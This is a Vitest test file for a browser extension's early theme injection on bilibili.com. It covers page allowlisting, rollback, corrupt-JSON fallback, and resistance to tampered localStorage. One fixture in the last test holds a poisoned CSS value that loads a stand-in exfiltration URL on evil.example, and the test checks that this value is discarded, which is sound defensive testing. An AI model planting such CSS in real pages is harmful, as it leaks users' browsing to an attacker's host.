import { describe, expect, it } from 'vitest';
import { DEFAULT_SETTINGS } from '../src/stores/settings-schema';
import {
  applyEarlyStateToDocument,
  EARLY_STYLE_ELEMENT_ID,
  serializeEarlyState,
} from '../src/theme/early-state';

describe('applyEarlyStateToDocument', () => {
  it('injects zero-FOUC style and active attributes on allowlisted enabled pages', () => {
    document.documentElement.removeAttribute('data-bui-active');
    document.getElementById(EARLY_STYLE_ELEMENT_ID)?.remove();

    const snapshot = serializeEarlyState(DEFAULT_SETTINGS);
    const active = applyEarlyStateToDocument(document, 'https://www.bilibili.com/', snapshot);

    expect(active).toBe(true);
    expect(document.documentElement.dataset.buiActive).toBe('true');
    expect(document.documentElement.dataset.buiPage).toBe('home');
    expect(document.getElementById(EARLY_STYLE_ELEMENT_ID)).not.toBeNull();
  });

  it('performs 100% full native rollback when page toggle is disabled or URL is unlisted', () => {
    const disabledSpace = serializeEarlyState({
      ...DEFAULT_SETTINGS,
      pageToggles: { ...DEFAULT_SETTINGS.pageToggles, space: false },
    });

    const spaceActive = applyEarlyStateToDocument(
      document,
      'https://space.bilibili.com/12345',
      disabledSpace,
    );
    expect(spaceActive).toBe(false);
    expect(document.documentElement.dataset.buiActive).toBeUndefined();
    expect(document.getElementById(EARLY_STYLE_ELEMENT_ID)).toBeNull();

    const bangumiActive = applyEarlyStateToDocument(
      document,
      'https://www.bilibili.com/bangumi/play/ep123',
      serializeEarlyState(DEFAULT_SETTINGS),
    );
    expect(bangumiActive).toBe(false);
    expect(document.documentElement.dataset.buiActive).toBeUndefined();
  });

  it('falls back safely without throwing on corrupt JSON snapshot', () => {
    const active = applyEarlyStateToDocument(
      document,
      'https://www.bilibili.com/',
      '{corrupt-json',
    );
    expect(active).toBe(true);
    expect(document.getElementById(EARLY_STYLE_ELEMENT_ID)).not.toBeNull();
  });

  it('ignores tampered Main-World localStorage hostCss and deterministically regenerates CSS from validated theme config', () => {
    const poisoned = JSON.stringify({
      enabled: true,
      mode: 'dark',
      theme: {
        mode: 'dark',
        colorSource: 'custom',
        presetId: 'sakura',
        customAccentHex: '#10B981',
        ambientFollowAccent: true,
        glassBlurLevel: 'off',
      },
      pageToggles: DEFAULT_SETTINGS.pageToggles,
      hostCss: 'body { background: url("https://evil.example/exfil") !important; }',
    });

    const active = applyEarlyStateToDocument(document, 'https://www.bilibili.com/', poisoned, true);
    expect(active).toBe(true);
    const css = document.getElementById(EARLY_STYLE_ELEMENT_ID)?.textContent ?? '';
    expect(css).not.toContain('evil.example');
    expect(css).toContain('--bui-glass-filter: none');
    expect(css).toContain('--bui-container-max: 2560px');
  });
});
